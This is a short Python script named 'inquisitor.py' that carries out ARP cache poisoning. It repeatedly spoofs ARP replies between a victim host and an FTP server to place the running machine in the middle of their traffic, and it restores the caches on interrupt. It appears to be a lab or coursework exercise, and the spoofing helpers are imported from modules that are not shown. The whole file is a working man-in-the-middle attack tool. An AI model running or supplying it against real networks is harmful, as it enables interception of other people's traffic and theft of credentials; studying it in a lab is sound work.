#!/usr/bin/env python3

import sys
import time
import signal
import argparse
from network import get_mac
from arp import spoof, restore


def main():
	if len(sys.argv) != 3:
		print("Usage: python3 inquisitor.py <victim_ip> <attacker_ip>")
		sys.exit(1)

	victim_ip = sys.argv[1]
	ftp_ip = sys.argv[2]

	try:
		victim_mac = get_mac(victim_ip)
		ftp_mac = get_mac(ftp_ip)
	except RuntimeError as e:
		print(f"Error: {e}")
		sys.exit(1)

	def signal_handler(sig, frame):
		print(f"\nRestoring ARP...")
		restore(victim_ip, victim_mac, ftp_ip, ftp_mac)
		restore(ftp_ip, ftp_mac, victim_ip, victim_mac)
		sys.exit(0)

	signal.signal(signal.SIGINT, signal_handler)

	print("Starting ARP spoof...")

	while True:
		spoof(victim_ip, victim_mac, ftp_ip)
		spoof(ftp_ip, ftp_mac, victim_ip)
		time.sleep(2)


if __name__ == "__main__":
	main()
